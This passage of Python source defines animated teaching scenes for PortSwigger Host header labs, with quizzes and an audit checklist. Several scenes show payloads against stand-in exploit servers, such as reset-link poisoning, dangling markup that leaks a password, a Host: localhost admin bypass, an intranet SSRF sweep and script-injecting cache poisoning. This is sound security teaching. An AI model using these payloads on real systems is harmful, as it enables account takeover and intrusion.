                {"name": "Host: EXPLOIT-SERVER.net", "body": "username=carlos", "status": "200 OK"}],
            "button": "Send", "note": "change the Host header to your exploit server's domain name",
        }, [("url", "wipe"), ("tab.0", "reveal"), ("tab.1", "reveal"), ("tab.2", "reveal"), ("send", "snap"), ("note", "wipe")]),
        el("log", "TerminalPanel", {
            "title": "EXPLOIT SERVER ACCESS LOG", "prompt": "log$",
            "command": "GET /forgot-password?temp-forgot-password-token=5d7a...",
            "output": ["username=carlos", "temp-forgot-password-token=5d7a..."],
        }, [("cmd", "type"), ("output", "reveal")]),
        el("login", "BrowserPage", {
            "url": "/login", "title": "Signed in as: carlos", "lines": ["carlos"], "status": "200 OK",
        }, [("url", "reveal"), ("title", "stamp"), ("line.0", "reveal")]),
        el("solved", "StampCard", {"stamp": "LAB SOLVED", "sub": "Signed in as: carlos"}, [("stamp", "stamp"), ("card", "reveal")]),
        el("status", "StatusTable", {
            "caption": "THE WALKTHROUGH",
            "rows": [
                {"method": "POST", "path": "/forgot-password", "status": "200", "note": "Host: EXPLOIT-SERVER.net"},
                {"method": "GET", "path": "/email", "status": "200", "note": "temp-forgot-password-token"},
                {"method": "GET", "path": "/forgot-password", "status": "200", "note": "username=carlos"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "stamp")]),
        el("steps", "StepLadder", {
            "title": "END TO END",
            "steps": [{"n": "1", "label": "request a reset"}, {"n": "2", "label": "read the mail"},
                      {"n": "3", "label": "swap Host"}, {"n": "4", "label": "username=carlos"}, {"n": "5", "label": "LAB SOLVED"}],
        }, [("step.0", "reveal"), ("step.1", "reveal"), ("step.2", "reveal"), ("step.3", "reveal"), ("step.4", "stamp")]),
        el("ev", "EvidenceTable", {
            "title": "WHAT MOVED",
            "rows": [
                {"observed": "the mail", "means": "From: no-reply@EXPLOIT-SERVER.net", "tone": "ok"},
                {"observed": "the domain", "means": "EXPLOIT-SERVER.net", "tone": "bad"},
                {"observed": "the token", "means": "temp-forgot-password-token", "tone": "warn"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("count", "CounterBoard", {
            "title": "ONE HEADER",
            "stats": [{"label": "requests", "from": 1, "to": 1}, {"label": "Host headers", "from": 0, "to": 1},
                      {"label": "accounts", "from": 0, "to": 1}],
        }, [("count.0", "reveal"), ("count.1", "count"), ("count.2", "stamp")])],
    "front": "log",
    "flow": [("lab", 2), ("hist", 2), ("rep", 3), ("log", 2), ("login", 2), ("steps", 2), ("status", 1), ("ev", 1), ("solved", 1), ("count", 1)],
    "plan_sources": [LAB_BASIC, PWS],
}

# ============================================================================ 07 QUIZ
B07 = {
    "part": 2, "zone": "QUIZ CARD", "layout": "b07",
    "name": "Quiz 1: a validated Host and a forwarded one",
    "context": "Host validation · X-Forwarded-Host · reset link",
    "elements": [
        el("quiz", "QuizCard", {
            "kicker": "QUIZ · 1 OF 2",
            "question": "A front end validates Host against the app's own domain. The framework then prefers X-Forwarded-Host whenever it is present, and builds reset links from that value. Which request poisons the link?",
            "options": [
                "1) Host: exploit.net, with no forwarded header",
                "2) Host: app.example.com plus X-Forwarded-Host: exploit.net",
                "3) Both are rejected because Host validation ran first"],
            "answer": 1, "timer": 6,
        }, [("question", "type"), ("option.0", "reveal"), ("option.1", "reveal"), ("option.2", "reveal"),
            ("timer", "count"), ("answer", "stamp")]),
        el("ev", "EvidenceTable", {
            "title": "TWO HEADERS",
            "rows": [
                {"observed": "Host: app.example.com", "means": "validates Host", "tone": "ok"},
                {"observed": "X-Forwarded-Host: exploit.net", "means": "prefers X-Forwarded-Host", "tone": "bad"},
                {"observed": "the reset link", "means": "attacker controlled forwarded host", "tone": "bad"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("diff", "DiffPanel", {
            "title": "WHICH VALUE WINS",
            "left": {"label": "Host: exploit.net", "lines": ["with no forwarded header"]},
            "right": {"label": "X-Forwarded-Host: exploit.net", "lines": ["Host: app.example.com"]},
        }, [("l.0", "reveal"), ("r.0", "stamp")]),
        el("flow", "FlowLanes", {
            "left": {"title": "front end validates Host", "tone": "mint", "lines": ["app.example.com"]},
            "right": {"title": "framework prefers X-Forwarded-Host", "tone": "amber", "lines": ["exploit.net"]},
        }, [ ("left.0", "reveal"), ("right.0", "stamp")]),
        el("count", "CounterBoard", {
            "title": "THE NUMBERS",
            "stats": [{"label": "headers", "from": 1, "to": 2}, {"label": "validations", "from": 2, "to": 1},
                      {"label": "reset links", "from": 0, "to": 1}],
        }, [("count.0", "count"), ("count.1", "reveal"), ("count.2", "stamp")]),
        el("verdict", "VerdictCard", {
            "verdict": "OPTION 2",
            "reason": "Host: app.example.com plus X-Forwarded-Host: exploit.net",
            "ok": True, "detail": "attacker controlled forwarded host",
        }, [("verdict", "stamp"), ("reason", "type"), ("detail", "reveal")])],
    "fixed": [("quiz", "question"), ("quiz", "option.0"), ("quiz", "option.1"), ("quiz", "option.2"),
              ("quiz", "timer"), ("quiz", "answer")],
    "flow": [("quiz", 6), ("ev", 1), ("diff", 1), ("flow", 1), ("count", 1), ("verdict", 1)],
    "plan_sources": [PWS, LAB_BASIC],
}

# ============================================================================ 08
B08 = {
    "part": 3, "zone": "L/R SPLIT", "layout": "b08",
    "name": "Host header authentication bypass",
    "context": "PortSwigger · APPRENTICE · Host: localhost · routing",
    "elements": [
        el("lab", "LabCard", {
            "title": "Host header authentication bypass", "difficulty": "APPRENTICE",
            "blurb": "the panel can be accessed by local users", "creds": "wiener:peter",
            "cta": "GET /admin/delete?username=carlos",
        }, LAB),
        el("robots", "BrowserPage", {
            "url": "/robots.txt", "title": "robots.txt", "lines": ["Disallow: /admin"],
        }, [("url", "wipe"), ("title", "reveal"), ("line.0", "reveal")]),
        el("denied", "BrowserPage", {
            "url": "/admin", "title": "Admin panel: local users only", "lines": ["denied"], "status": "403",
        }, [("url", "reveal"), ("title", "stamp"), ("line.0", "wipe")]),
        el("rep", "RepeaterTabs", {
            "url": "GET /admin",
            "tabs": [{"name": "Host: localhost", "body": "GET /admin", "status": "200 OK"},
                     {"name": "Host: localhost", "body": "admin panel", "status": "200 OK"}],
            "button": "Send", "note": "change the Host header to localhost",
        }, [("url", "wipe"), ("tab.0", "reveal"), ("tab.1", "reveal"), ("send", "snap"), ("note", "wipe")]),
        el("gate", "GateScene", {
            "token": {"label": "GET /admin", "sub": "Host: localhost"},
            "slot": "local users only",
            "id": {"label": "admin panel", "sub": "Host: localhost"},
            "banner": "Admin panel: local users only",
        }, [("token", "reveal"), ("slot", "snap"), ("id", "stamp"), ("banner", "wipe")]),
        el("hist", "HttpHistory", {
            "caption": "PROXY · HTTP HISTORY",
            "rows": [
                {"method": "GET", "path": "/robots.txt", "status": "200", "note": "Disallow: /admin"},
                {"method": "GET", "path": "/admin", "status": "403", "note": "Admin panel: local users only"},
                {"method": "GET", "path": "/admin", "status": "200", "note": "Host: localhost"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("del", "RequestEditor", {
            "title": "DELETE carlos", "method": "GET", "path": "/admin/delete?username=carlos",
            "lines": ["Host: localhost", "username=carlos"], "footer": "deleted",
        }, [("line.0", "reveal"), ("line.1", "reveal")]),
        el("sess", "SessionTable", {
            "title": "ADMIN PANEL USERS",
            "rows": [{"sid": "carlos", "user": "delete", "note": "local users"},
                     {"sid": "wiener", "user": "delete", "note": "Host: localhost"}],
        }, [("row.0", "reveal"), ("row.1", "stamp")]),
        el("ev", "EvidenceTable", {
            "title": "THE CHECK",
            "rows": [
                {"observed": "GET /admin", "means": "Admin panel: local users only", "tone": "bad"},
                {"observed": "Host: localhost", "means": "admin panel", "tone": "bad"},
                {"observed": "GET /admin/delete?username=carlos", "means": "delete the user carlos", "tone": "bad"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")])],
    "flow": [("lab", 2), ("robots", 2), ("denied", 2), ("rep", 3), ("gate", 2), ("hist", 1), ("del", 2), ("sess", 1), ("ev", 1)],
    "plan_sources": [LAB_AUTH, PWS],
}

# ============================================================================ 09
B09 = {
    "part": 3, "zone": "L/R SPLIT", "layout": "b09",
    "name": "Routing-based SSRF into the intranet",
    "context": "PortSwigger · PRACTITIONER · Host: 192.168.0.§0§",
    "elements": [
        el("lab", "LabCard", {
            "title": "Routing-based SSRF", "difficulty": "PRACTITIONER",
            "blurb": "access an insecure intranet admin panel located on an internal IP address",
            "cta": "delete the user carlos",
        }, LAB),
        el("stack", "DanceBand", {
            "title": "The Routing Stack",
            "nodes": ["Browser", "Host header", "CDN cache", "Load balancer", "Back-end vhost", "Absolute URL"],
            "flaws": [{"at": 1, "label": "Host: a1b2.oastify.com"}, {"at": 3, "label": "192.168.0.§0§"}],
            "highlight": 3,
        }, [("node.0", "reveal"), ("node.1", "pulse"), ("node.2", "reveal"), ("node.3", "stamp"), ("flaw.0", "stamp"), ("flaw.1", "stamp")]),
        el("req", "RequestEditor", {
            "title": "COLLABORATOR PAYLOAD", "method": "GET", "path": "/",
            "lines": ["Host: a1b2.oastify.com"], "footer": "Insert Collaborator payload",
        }, [("line.0", "type")]),
        el("collab", "TerminalPanel", {
            "title": "COLLABORATOR", "prompt": "collab$", "command": "Poll now",
            "output": ["HTTP GET /", "Host: a1b2.oastify.com"],
        }, [("cmd", "type"), ("output", "reveal")]),
        el("intr", "RepeaterTabs", {
            "url": "Host: 192.168.0.§0§",
            "tabs": [{"name": "From: 0", "body": "To: 255", "status": "302"},
                     {"name": "Step: 1", "body": "Location: /admin", "status": "302"}],
            "button": "Start attack", "note": "Host: 192.168.0.§0§",
        }, [("url", "wipe"), ("tab.0", "reveal"), ("tab.1", "stamp"), ("send", "snap")]),
        el("probe", "ProbeTable", {
            "title": "THE INTRANET RANGE",
            "probes": [{"probe": "192.168.0.0", "code": "—", "note": "Host"},
                       {"probe": "192.168.0.1", "code": "302", "note": "Location: /admin"},
                       {"probe": "192.168.0.255", "code": "—", "note": "Host"}],
        }, [("probe.0", "reveal"), ("probe.1", "stamp"), ("probe.2", "reveal")]),
        el("hist", "HttpHistory", {
            "caption": "PROXY · THE 302",
            "rows": [{"method": "GET", "path": "/", "status": "302", "note": "Location: /admin"},
                     {"method": "GET", "path": "/admin", "status": "200", "note": "admin panel"}],
        }, [("row.0", "reveal"), ("row.1", "stamp")]),
        el("admin", "BrowserPage", {
            "url": "/admin", "title": "Admin panel", "lines": ["carlos", "delete"], "status": "200 OK",
        }, [("url", "reveal"), ("title", "stamp"), ("line.0", "reveal")]),
        el("count", "CounterBoard", {
            "title": "THE RANGE",
            "stats": [{"label": "addresses", "from": 0, "to": 255}, {"label": "302 responses", "from": 0, "to": 1},
                      {"label": "inputs", "from": 0, "to": 1}],
        }, [("count.0", "count"), ("count.1", "stamp"), ("count.2", "reveal")])],
    "flow": [("lab", 2), ("stack", 3), ("req", 2), ("collab", 2), ("intr", 3), ("probe", 2), ("hist", 1), ("admin", 2), ("count", 1)],
    "plan_sources": [LAB_SSRF, PWS],
}

# ============================================================================ 10
B10 = {
    "part": 3, "zone": "L/R SPLIT", "layout": "b10",
    "name": "Absolute URIs and connection state",
    "context": "GET https://LAB-ID.web-security-academy.net/ · Host: 192.168.0.1",
    "elements": [
        el("req", "RequestEditor", {
            "title": "ABSOLUTE URI", "method": "GET",
            "path": "https://LAB-ID.web-security-academy.net/",
            "lines": ["Host: 192.168.0.1", "front end validates the URI, not Host"],
        }, [("line.0", "type"), ("line.1", "reveal")]),
        el("exch", "BrowserExchange", {
            "url": "GET /admin", "method": "GET", "path": "/admin",
            "request": ["Host: 192.168.0.1"], "status": "200", "response": ["admin panel"],
        }, [("url", "reveal"), ("request", "reveal"), ("status", "stamp")]),
        el("rep", "RepeaterTabs", {
            "url": "tab 1 + tab 2",
            "tabs": [{"name": "tab 1", "body": "GET / Host: LAB-ID...", "status": "200 OK"},
                     {"name": "tab 2", "body": "GET /admin Host: 192.168.0.1", "status": "200 OK"}],
            "button": "Send group in parallel", "note": "one socket spanning both",
        }, [("tab.0", "reveal"), ("tab.1", "reveal"), ("send", "snap"), ("note", "wipe")]),
        el("lane", "FlowLanes", {
            "left": {"title": "tab 1", "tone": "mint", "lines": ["GET /", "Host: LAB-ID..."]},
            "right": {"title": "tab 2", "tone": "amber", "lines": ["GET /admin", "Host: 192.168.0.1"]},
        }, [("left.0", "reveal"), ("left.1", "reveal"), ("right.0", "reveal"), ("right.1", "stamp")]),
        el("time", "SubstateTimeline", {
            "title": "ONE KEEP-ALIVE CONNECTION",
            "steps": [{"label": "request one", "sub": "Host: LAB-ID..."},
                      {"label": "validation happened once", "sub": "request one"},
                      {"label": "request two", "sub": "Host: 192.168.0.1"},
                      {"label": "GET /admin", "sub": "200"}],
            "slot": {"name": "socket", "value": "request one"},
            "swap": "request two",
            "mail": "one socket spanning both",
        }, [("slot", "reveal"), ("step.0", "reveal"), ("step.1", "reveal"), ("swap", "stamp"), ("step.2", "reveal"), ("step.3", "reveal"), ("mail", "wipe")]),
        el("route", "RouteScene", {
            "passes": [{"n": "1", "title": "absolute URI", "sub": "GET https://LAB-ID.web-security-academy.net/"},
                       {"n": "2", "title": "Host: 192.168.0.1", "sub": "front end validates the URI, not Host"},
                       {"n": "3", "title": "GET /admin", "sub": "200"}],
            "checkpoints": [{"label": "front end"}, {"label": "the URI"}, {"label": "back end"}],
        }, [("pass.0", "reveal"), ("check.0", "reveal"), ("pass.1", "reveal"), ("check.1", "stamp"), ("pass.2", "reveal")]),
        el("rule", "RuleBanner", {
            "text": "validation happened once, on request one", "tag": "CONNECTION STATE",
            "icon": "\uf0c1", "color": "#F0786E",
        }, [("text", "wipe"), ("banner", "pulse")]),
        el("chain", "RedirectChain", {
            "title": "THE TWO TRICKS", "hops": [
                {"status": "200", "url": "https://LAB-ID.web-security-academy.net/", "note": "front end validates the URI, not Host"},
                {"status": "200", "url": "/admin", "note": "Host: 192.168.0.1"},
            ],
        }, [("hop.0", "reveal"), ("hop.1", "stamp")]),
        el("hist", "HttpHistory", {
            "caption": "PROXY · TWO TRICKS",
            "rows": [{"method": "GET", "path": "https://LAB-ID.../", "status": "200", "note": "Host: 192.168.0.1"},
                     {"method": "GET", "path": "/admin", "status": "200", "note": "same socket"}],
        }, [("row.0", "reveal"), ("row.1", "stamp")])],
    "flow": [("req", 3), ("exch", 2), ("rep", 2), ("lane", 2), ("time", 3), ("route", 2), ("rule", 1), ("chain", 1), ("hist", 1)],
    "plan_sources": [LAB_PARSING, LAB_CONN, PWS],
}

# ============================================================================ 11
B11 = {
    "part": 4, "zone": "L/R SPLIT", "layout": "b11",
    "name": "Dangling markup in the reset email",
    "context": "PortSwigger · EXPERT · DOMPurify · arbitrary port",
    "elements": [
        el("lab", "LabCard", {
            "title": "Password reset poisoning via dangling markup", "difficulty": "EXPERT",
            "blurb": "a new password is sent directly in the email body text",
            "cta": "raw HTML",
        }, LAB),
        el("code", "CodePanel", {
            "title": "EMAIL HTML", "language": "html",
            "lines": ["...href='https://LAB-ID.web-security-academy.net:PORT/forgot-password'"],
        }, [("line.0", "type")]),
        el("payload", "RequestEditor", {
            "title": "THE PORT PAYLOAD", "method": "POST", "path": "/forgot-password",
            "lines": ["Host: LAB-ID.web-security-academy.net:'<a href=\"//EXPLOIT-SERVER.net/?"],
            "edit": {"at": 0, "label": "Host"},
        }, [("line.0", "type"), ("edit", "snap")]),
        el("raw", "CodePanel", {
            "title": "RAW HTML", "language": "html",
            "lines": ["most of the content is missing", "...New password: k4t9..."],
        }, [("line.0", "reveal"), ("line.1", "reveal")]),
        el("log", "TerminalPanel", {
            "title": "EXPLOIT SERVER ACCESS LOG", "prompt": "log$",
            "command": "GET /?/login'>[...New password: k4t9...]",
            "output": ["New password: k4t9..."],
        }, [("cmd", "type"), ("output", "reveal")]),
        el("diff", "DiffPanel", {
            "title": "RENDERED vs RAW",
            "left": {"label": "rendered email", "lines": ["DOMPurify"]},
            "right": {"label": "raw HTML", "lines": ["unescaped, single-quoted string"]},
        }, [("l.0", "reveal"), ("r.0", "stamp")]),
        el("peel", "PeelCard", {
            "title": "DANGLING MARKUP", "surface": "raw mail with most content missing",
            "under": "New password: k4t9...", "underLabel": "access log",
        }, [("surface", "reveal"), ("under", "peel")]),
        el("flow", "FlowLanes", {
            "left": {"title": "malicious port", "tone": "amber", "lines": ["Host: LAB-ID.web-security-academy.net:'<a href=..."]},
            "right": {"title": "the rest of the mail", "tone": "mint", "lines": ["New password: k4t9..."]},
        }, [("left.0", "reveal"), ("right.0", "stamp")]),
        el("pay", "PayloadEditor", {
            "title": "THE PORT PAYLOAD", "variants": [
                {"text": "Host: LAB-ID.web-security-academy.net:PORT", "note": "arbitrary, non-numeric port"},
                {"text": "Host: LAB-ID.web-security-academy.net:'<a href=\"//EXPLOIT-SERVER.net/?", "note": "dangling markup", "flag": True},
            ],
        }, [("variant.0", "reveal"), ("variant.1", "stamp")]),
        el("attack", "AttackCard", {
            "name": "Password reset poisoning via dangling markup", "severity": "high",
            "precondition": "arbitrary, non-numeric port", "impact": "the new password",
        }, [("name", "reveal"), ("severity", "stamp"), ("precondition", "reveal"), ("impact", "reveal")])],
    "front": "log",
    "flow": [("lab", 2), ("code", 2), ("payload", 2), ("raw", 2), ("log", 2), ("diff", 1), ("flow", 1), ("peel", 1), ("pay", 1), ("attack", 1)],
    "plan_sources": [LAB_DANGLING, PWS],
}

# ============================================================================ 12
B12 = {
    "part": 4, "zone": "L/R SPLIT", "layout": "b12",
    "order": ["lane", "visitor", "lab", "req", "code", "resp", "cookies", "count", "ev", "chain"],
    "name": "Cache poisoning via ambiguous requests",
    "context": "PortSwigger · PRACTITIONER · GET /?cb=123 · X-Cache: hit · JavaScript",
    "elements": [
        el("lab", "LabCard", {
            "title": "Web cache poisoning via ambiguous requests", "difficulty": "PRACTITIONER",
            "blurb": "poison the cache so the home page executes alert(document.cookie)",
        }, LAB),
        el("req", "RequestEditor", {
            "title": "TWO HOST HEADERS", "method": "GET", "path": "/?cb=123",
            "lines": ["Host: LAB-ID.web-security-academy.net", "Host: EXPLOIT-SERVER.net"],
            "edit": {"at": 1, "label": "second Host"}, "footer": "GET /?cb=123",
        }, [("line.0", "reveal"), ("line.1", "stamp"), ("edit", "snap")]),
        el("lane", "DualLane", {
            "title": "TWO READERS", "laneA": {"label": "hop A", "sub": "trusts: first Host"},
            "laneB": {"label": "hop B", "sub": "trusts: second Host"},
            "read": {"label": "hop A", "sub": "keeps page"}, "gap": {"label": "cache key", "sub": "the path"},
            "write": {"label": "hop B", "sub": "<script src=\"https://EXPLOIT-SERVER.net/resources/js/tracking.js\"></script>"},
            "sub": "ambiguous requests",
        }, [("laneA", "reveal"), ("laneB", "slide"), ("read", "reveal"), ("gap", "reveal"), ("write", "stamp")]),
        el("code", "CodePanel", {
            "title": "POISONED RESPONSE", "language": "html",
            "lines": ["<script src=\"https://EXPLOIT-SERVER.net/resources/js/tracking.js\"></script>"],
        }, [("line.0", "reveal")]),
        el("resp", "ResponsePanel", {
            "title": "HTTP/1.1", "status": "200 OK", "headers": ["X-Cache: hit"],
            "lines": ["tracking.js"], "footer": "serves it to everyone",
        }, [("status", "stamp"), ("header.0", "reveal"), ("line.0", "reveal")]),
        el("visitor", "BrowserPage", {
            "url": "/?cb=123", "title": "visitor's browser", "lines": ["tracking.js"], "status": "200 OK",
        }, [("url", "reveal"), ("title", "reveal"), ("line.0", "stamp")]),
        el("cookies", "CookieJar", {
            "title": "THE CACHE KEY", "cookies": [{"name": "/?cb=123", "value": "the path", "flags": "cache key"}],
        }, [("cookie.0", "reveal")]),
        el("count", "CounterBoard", {
            "title": "TWO SENDS",
            "stats": [{"label": "Host headers", "from": 1, "to": 2}, {"label": "requests", "from": 1, "to": 2},
                      {"label": "X-Cache: hit", "from": 0, "to": 1}],
        }, [("count.0", "count"), ("count.1", "count"), ("count.2", "stamp")]),
        el("ev", "EvidenceTable", {
            "title": "WHO TRUSTS WHAT",
            "rows": [
                {"observed": "hop A", "means": "trusts: first Host", "tone": "ok"},
                {"observed": "hop B", "means": "trusts: second Host", "tone": "bad"},
                {"observed": "the visitor", "means": "loads the script", "tone": "bad"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("chain", "RedirectChain", {
            "title": "THE CACHE HIT", "hops": [
                {"status": "200", "url": "/?cb=123", "note": "first send"},
                {"status": "hit", "url": "/?cb=123", "note": "X-Cache: hit"}],
        }, [("hop.0", "reveal"), ("hop.1", "stamp")])],
    "flow": [("lab", 2), ("req", 3), ("lane", 3), ("code", 2), ("resp", 2), ("visitor", 1), ("cookies", 1), ("count", 1), ("ev", 1), ("chain", 1)],
    "plan_sources": [LAB_CACHE, KETTLE, PWS],
}

# ============================================================================ 13
B13 = {
    "part": 4, "zone": "L/R SPLIT", "layout": "b13",
    "name": "Kettle's 2018 cache poisoning, three real sites",
    "context": "James Kettle · Web Cache Poisoning · JavaScript · Varnish · Cloudflare · HubSpot",
    "elements": [
        el("art", "ArticleCard", {
            "source": "PortSwigger Research", "date": "9 August 2018", "kicker": "James Kettle",
            "headline": "Practical Web Cache Poisoning",
            "lines": ["Web caches sit between the user and the application server", "any difference in the response triggered by an unkeyed input"],
        }, ART),
        el("redhat", "HeaderInspector", {
            "title": "RED HAT", "pairs": [
                {"k": "GET /en?cb=1", "v": "Host: www.redhat.com"},
                {"k": "X-Forwarded-Host", "v": "canary", "flag": True},
                {"k": "og:image", "v": "https://canary/cms/social.png"}], "footer": "Open Graph URL inside a meta tag",
        }, [("pair.0", "reveal"), ("pair.1", "stamp"), ("pair.2", "reveal")]),
        el("unity", "CodePanel", {
            "title": "UNITY3D.COM", "language": "http",
            "lines": ["GET / HTTP/1.1", "Host: unity3d.com", "X-Host: portswigger-labs.net",
                      "Via: 1.1 varnish-v4", "<script src=\"https://portswigger-labs.net/sites/files/foo.js\"></script>"],
        }, [("line.0", "reveal"), ("line.1", "reveal"), ("line.2", "stamp"), ("line.3", "reveal"), ("line.4", "stamp")]),
        el("good", "CodePanel", {
            "title": "GOODHIRE", "language": "http",
            "lines": ["GET / HTTP/1.1", "Host: www.goodhire.com", "X-Forwarded-Host: portswigger-labs-4223616.hs-sites.com",
                      "<script>alert(document.domain)</script>", "CF-Cache-Status: HIT"],
        }, [("line.0", "reveal"), ("line.1", "reveal"), ("line.2", "stamp"), ("line.3", "reveal"), ("line.4", "stamp")]),
        el("tl", "TimelineBand", {
            "caption": "THREE CACHES",
            "events": [
                {"date": "Red Hat", "label": "X-Forwarded-Host", "sub": "Open Graph image URL"},
                {"date": "unity3d.com", "label": "X-Host", "sub": "Varnish cache"},
                {"date": "Goodhire", "label": "X-Forwarded-Host", "sub": "Cloudflare cached this response"}],
        }, [("card.0", "reveal"), ("card.1", "reveal"), ("card.2", "stamp")]),
        el("src", "SourceRail", {
            "title": "SOURCES",
            "sources": [{"name": "PortSwigger Research", "date": "9 August 2018", "tag": "kettle"},
                        {"name": "www.redhat.com", "date": "GET /en?cb=1", "tag": "og:image"},
                        {"name": "unity3d.com", "date": "GET /", "tag": "varnish-v4"},
                        {"name": "www.goodhire.com", "date": "GET /", "tag": "CF-Cache-Status"}],
        }, [("src.0", "reveal"), ("src.1", "reveal"), ("src.2", "reveal"), ("src.3", "reveal")]),
        el("ev", "EvidenceTable", {
            "title": "ONE HEADER FAMILY",
            "rows": [
                {"observed": "Red Hat", "means": "Open Graph image URL", "tone": "bad"},
                {"observed": "unity3d.com", "means": "script", "tone": "bad"},
                {"observed": "Goodhire", "means": "alert(document.domain)", "tone": "bad"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("impact", "ImpactMeter", {
            "title": "THREE DIFFERENT CACHES",
            "bars": [{"label": "Red Hat", "value": 0.3, "display": "meta tag", "note": "og:image"},
                     {"label": "unity3d.com", "value": 0.6, "display": "varnish-v4", "note": "script"},
                     {"label": "Goodhire", "value": 0.9, "display": "CF-Cache-Status: HIT", "note": "Cloudflare"}],
        }, [("bar.0", "count"), ("bar.1", "count"), ("bar.2", "stamp")]),
        el("quote", "ResearchQuote", {
            "kicker": "PRACTICAL WEB CACHE POISONING",
            "quote": "any difference in the response triggered by an unkeyed input may be stored and served to other users",
            "attribution": "James Kettle", "source": "PortSwigger Research",
        }, [("quote", "type"), ("attribution", "reveal")])],
    "flow": [("art", 2), ("redhat", 3), ("unity", 3), ("good", 3), ("tl", 1), ("src", 1), ("ev", 1), ("impact", 1), ("quote", 1)],
    "plan_sources": [KETTLE, PWS],
}

# ============================================================================ 14 QUIZ
B14 = {
    "part": 4, "zone": "QUIZ CARD", "layout": "b14",
    "name": "Quiz 2: filling the cache",
    "context": "CDN keys on path only · X-Forwarded-Host · Open Graph URL",
    "elements": [
        el("quiz", "QuizCard", {
            "kicker": "QUIZ · 2 OF 2",
            "question": "A CDN keys on path only and validates Host at the edge. It forwards X-Forwarded-Host to the origin, which prints that value in an Open Graph URL. Which request gets an exploit cached?",
            "options": [
                "1) Host: evil.com, sent once",
                "2) Host: site.com plus X-Forwarded-Host: evil.com, sent twice",
                "3) A POST with no Host header at all"],
            "answer": 1, "timer": 6,
        }, [("question", "type"), ("option.0", "reveal"), ("option.1", "reveal"), ("option.2", "reveal"),
            ("timer", "count"), ("answer", "stamp")]),
        el("ev", "EvidenceTable", {
            "title": "THE CACHE KEY",
            "rows": [
                {"observed": "the CDN", "means": "keys on path only", "tone": "bad"},
                {"observed": "X-Forwarded-Host", "means": "X-Forwarded-Host: evil.com", "tone": "bad"},
                {"observed": "the origin", "means": "prints that value", "tone": "bad"}],
        }, [("row.0", "reveal"), ("row.1", "stamp"), ("row.2", "reveal")]),
        el("flow", "FlowLanes", {
            "left": {"title": "the cache", "tone": "amber", "lines": ["keys on path only", "validates Host at the edge"]},
            "right": {"title": "the origin", "tone": "mint", "lines": ["X-Forwarded-Host: evil.com", "Open Graph URL"]},
        }, [("left.0", "reveal"), ("left.1", "reveal"), ("right.0", "stamp")]),
        el("count", "CounterBoard", {
            "title": "TWO SENDS",
            "stats": [{"label": "Host", "from": 1, "to": 1}, {"label": "X-Forwarded-Host", "from": 0, "to": 1},
                      {"label": "cache fills", "from": 0, "to": 1}],
        }, [("count.0", "reveal"), ("count.1", "count"), ("count.2", "stamp")]),
        el("verdict", "VerdictCard", {
            "verdict": "OPTION 2",
            "reason": "Host: site.com plus X-Forwarded-Host: evil.com, sent twice",
            "ok": True, "detail": "sent twice",
        }, [("verdict", "stamp"), ("reason", "type"), ("detail", "reveal")]),
        el("rule", "RuleBanner", {
            "text": "sent twice", "tag": "OPTION 2",
            "icon": "\uf00c", "color": "#8CCB9A",
        }, [("text", "wipe"), ("banner", "pulse")])],
    "fixed": [("quiz", "question"), ("quiz", "option.0"), ("quiz", "option.1"), ("quiz", "option.2"),
              ("quiz", "timer"), ("quiz", "answer")],
    "flow": [("quiz", 6), ("ev", 1), ("flow", 1), ("count", 1), ("verdict", 1), ("rule", 1)],
    "plan_sources": [LAB_CACHE, KETTLE, PWS],
}

# ============================================================================ 15
B15 = {
    "part": 5, "zone": "FULL", "layout": "b15",
    "order": ["check", "probe", "sign", "steps", "hdr", "count", "rule"],
    "name": "Host header verification checklist",
    "context": "six probes · Collaborator · X-Forwarded-Host · 192.168.0.0/24",
    "elements": [
        el("check", "Checklist", {
            "title": "Host Header Verification Checklist",
            "rows": [
                {"text": "1. Swap Host for a Collaborator domain; confirm an outbound fetch"},
                {"text": "2. Send an absolute URI in the request line and vary Host"},
                {"text": "3. Send duplicate Host headers"},
                {"text": "4. Add X-Forwarded-Host, X-Host, X-Original-URL"},
                {"text": "5. Fuzz the internal 192.168.0.0/24 range"},
                {"text": "6. Request a password reset with a forged Host"}],
        }, [("row.0", "reveal"), ("row.1", "reveal"), ("row.2", "reveal"), ("row.3", "reveal"),
            ("row.4", "reveal"), ("row.5", "stamp")]),
        el("probe", "ProbeTable", {
            "title": "SIX PROBES",
            "probes": [
                {"probe": "Collaborator domain", "code": "fetch", "note": "outbound"},
                {"probe": "absolute URI", "code": "URI", "note": "vary Host"},
                {"probe": "duplicate Host", "code": "2x", "note": "headers"},
                {"probe": "X-Forwarded-Host", "code": "X", "note": "X-Original-URL"},
                {"probe": "192.168.0.0/24", "code": "255", "note": "internal range"},
                {"probe": "password reset", "code": "forged", "note": "forged Host"}],
        }, [("probe.0", "reveal"), ("probe.1", "reveal"), ("probe.2", "reveal"),
            ("probe.3", "reveal"), ("probe.4", "reveal"), ("probe.5", "stamp")]),
        el("steps", "StepLadder", {
            "title": "AUDIT WITH SIX PROBES",
            "steps": [
                {"n": "1", "label": "Swap Host", "sub": "Collaborator domain"},
                {"n": "2", "label": "absolute URI", "sub": "different Host"},
                {"n": "3", "label": "duplicate Host headers"},
                {"n": "4", "label": "X-Forwarded-Host", "sub": "X-Host, X-Original-URL"},
                {"n": "5", "label": "192.168.0.0/24", "sub": "six probes"}],
        }, [("step.0", "reveal"), ("step.1", "reveal"), ("step.2", "reveal"), ("step.3", "reveal"), ("step.4", "stamp")]),
        el("hdr", "HeaderInspector", {
            "title": "THE HEADER FAMILY", "pairs": [
                {"k": "Host", "v": "Collaborator domain", "flag": True},
                {"k": "X-Forwarded-Host", "v": "X-Host"},
                {"k": "X-Original-URL", "v": "absolute URI"}], "footer": "six probes",
        }, [("pair.0", "reveal"), ("pair.1", "reveal"), ("pair.2", "reveal")]),
        el("sign", "SignoffBoard", {
            "title": "VERIFIED", "rows": [
                {"n": "1", "text": "outbound fetch"},
                {"n": "2", "text": "absolute URI"},
                {"n": "3", "text": "duplicate Host headers"},
                {"n": "4", "text": "password reset"}], "stamp": "SIX ROWS",
